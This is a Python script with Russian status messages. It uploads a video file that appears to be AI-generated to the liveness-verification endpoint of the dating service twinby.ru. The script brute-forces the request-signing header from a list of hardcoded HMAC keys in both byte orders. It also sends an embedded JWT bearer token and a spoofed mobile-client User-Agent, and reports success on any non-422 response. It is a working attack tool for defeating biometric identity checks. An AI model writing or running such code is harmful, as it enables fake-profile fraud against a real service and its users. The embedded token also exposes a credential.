import os, time, struct, uuid, requests, hmac, hashlib

JWT_TOKEN = "eyJhbGciOiJFUzI1NiIsImtpZCI6InQwaFVEaGgwbFYxK285SWhiaTJoQlZ1QnEzeUF6aURRR3RnRnJCdlVWbnMiLCJ0eXAiOiJKV1QifQ.eyJpc3MiOiJhdXRoLXNydiIsInN1YiI6IjEyMzEyMzU5Mzg5NTA1NDU0MDkiLCJleHAiOjE3OTU4MzE3ODksImlhdCI6MTc5NTgxMzcyOSwianRpIjoiYzFlY2YyNTItZDZlZi00M2U2LWEwOWUtZjBmZTlmMjM3MjdkIiwidmVyc2lvbiI6MywidHlwZSI6ImFjY2VzcyIsInNlc3Npb25faWQiOiJjNzE2NWUwMS1iYmQ2LTRjMzctODkzZS1jMzI4OTNjNjEwYzUiLCJjbGllbnRfaWQiOiIiLCJyb2xlIjp7ImlzX3N0YWZmIjpmYWxzZSwiaXNfYWRtaW4iOmZhbHNlfSwidXNlcl9pZCI6MTIzMTIzNTkzODk1MDU0NTQwOSwidXVpZCI6IjY4ODMyOTkzLWIwZWItNDUwNC04N2Q1LWFhMGZiMGZhMDQxZCIsInRlbmFudF9pZCI6IkNJUyJ9.qDGiLYlTpkaO1P1xmQqowXC6d6yekut9Vr0j7sgkj_wGmVVw9xoiv2hSiJ3Y-l8l7HYDSjf3nv3NWZXpt5O1Tw"
VIDEO_FILE = "grok-video-2a8a2b9f-6a6d-4ee1-9c82-7d9f3e5ed7c9.mp4"
API_URL = "https://twinby.ru/api/photo/liveness/v2"

KEYS = [
    "239efa9b23f8e3372f91741687a22c33",
    "2fecf12590caaa5bbc2af720a537278c",
    "7a99a5f6090cd506e518d15f2757b0c3",
    "365b59e01ec684d0d51fcbdff769a8d9",
    "eaa09abd0ff36cd97c16c3300ad66abb",
]

def generate_hmac_twpd(key_hex, ts, endian):
    key = bytes.fromhex(key_hex)
    if endian == "big":
        data = struct.pack(">Q", ts)
    else:
        data = struct.pack("<Q", ts)
    return hmac.new(key, data, hashlib.sha256).hexdigest()

def main():
    with open(VIDEO_FILE, "rb") as f:
        video_data = f.read()

    ts = int(time.time() * 1000)
    
    for key in KEYS:
        for endian in ["big", "little"]:
            twpd = generate_hmac_twpd(key, ts, endian)
            boundary = f"----WebKitFormBoundary{uuid.uuid4().hex}"
            body = (
                f"--{boundary}\r\n"
                f'Content-Disposition: form-data; name="data"; filename="REC{time.time_ns()}.mp4"\r\n'
                f"Content-Type: video/mp4\r\n\r\n"
            ).encode() + video_data + f"\r\n--{boundary}--\r\n".encode()

            headers = {
                "User-Agent": "Dart/3.11 (dart:io)",
                "Authorization": f"JWT {JWT_TOKEN}",
                "Content-Type": f"multipart/form-data; boundary={boundary}",
                "twpd": twpd,
            }

            print(f"[*] Пробуем HMAC ключ={key[:8]}... endian={endian}")
            try:
                resp = requests.post(API_URL, headers=headers, data=body, timeout=10)
                print(f"    -> {resp.status_code}: {resp.text[:100]}")
                if resp.status_code != 422:
                    print(f"\n[✅] УСПЕХ! Ключ={key}, endian={endian}")
                    print(f"    TWPD: {twpd}")
                    return
            except Exception as e:
                print(f"    -> Ошибка: {e}")

    print("\n[❌] HMAC не подошел.")

if __name__ == "__main__":
    main()